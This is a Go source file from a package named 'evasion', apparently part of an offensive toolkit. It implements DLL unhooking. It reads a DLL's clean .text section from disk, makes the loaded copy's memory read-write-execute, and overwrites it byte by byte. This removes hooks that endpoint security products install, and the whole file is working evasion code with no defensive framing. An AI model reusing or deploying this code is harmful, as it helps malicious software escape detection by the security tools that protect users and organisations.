package evasion


import (
	"golang.org/x/sys/windows"

	"log"
	"debug/pe"
	"unsafe"
)

func RefreshPE(name string) error {
	log.Printf("Reloading %s...\n", name)
	f, e := pe.Open(name)
	if e != nil {
		return e
	}

	x := f.Section(".text")
	ddf, e := x.Data()
	if e != nil {
		return e
	}
	return writeGoodBytes(ddf, name, x.VirtualAddress, x.Name, x.VirtualSize)
}

func writeGoodBytes(b []byte, pn string, virtualoffset uint32, secname string, vsize uint32) error {
	t, e := windows.LoadDLL(pn)
	if e != nil {
		return e
	}
	h := t.Handle
	dllBase := uintptr(h)

	dllOffset := uint(dllBase) + uint(virtualoffset)

	var old uint32
	e = windows.VirtualProtect(uintptr(dllOffset), uintptr(vsize), windows.PAGE_EXECUTE_READWRITE, &old)
	if e != nil {
		return e
	}
	log.Println("Made memory map RWX")

	for i := 0; i < int(vsize); i++ {
		loc := uintptr(dllOffset + uint(i))
		mem := (*[1]byte)(unsafe.Pointer(loc))
		(*mem)[0] = b[i]
	}

	log.Println("DLL overwritten")
	e = windows.VirtualProtect(uintptr(dllOffset), uintptr(vsize), old, &old)
	if e != nil {
		return e
	}
	log.Println("Restored memory map permissions")
	return nil
}
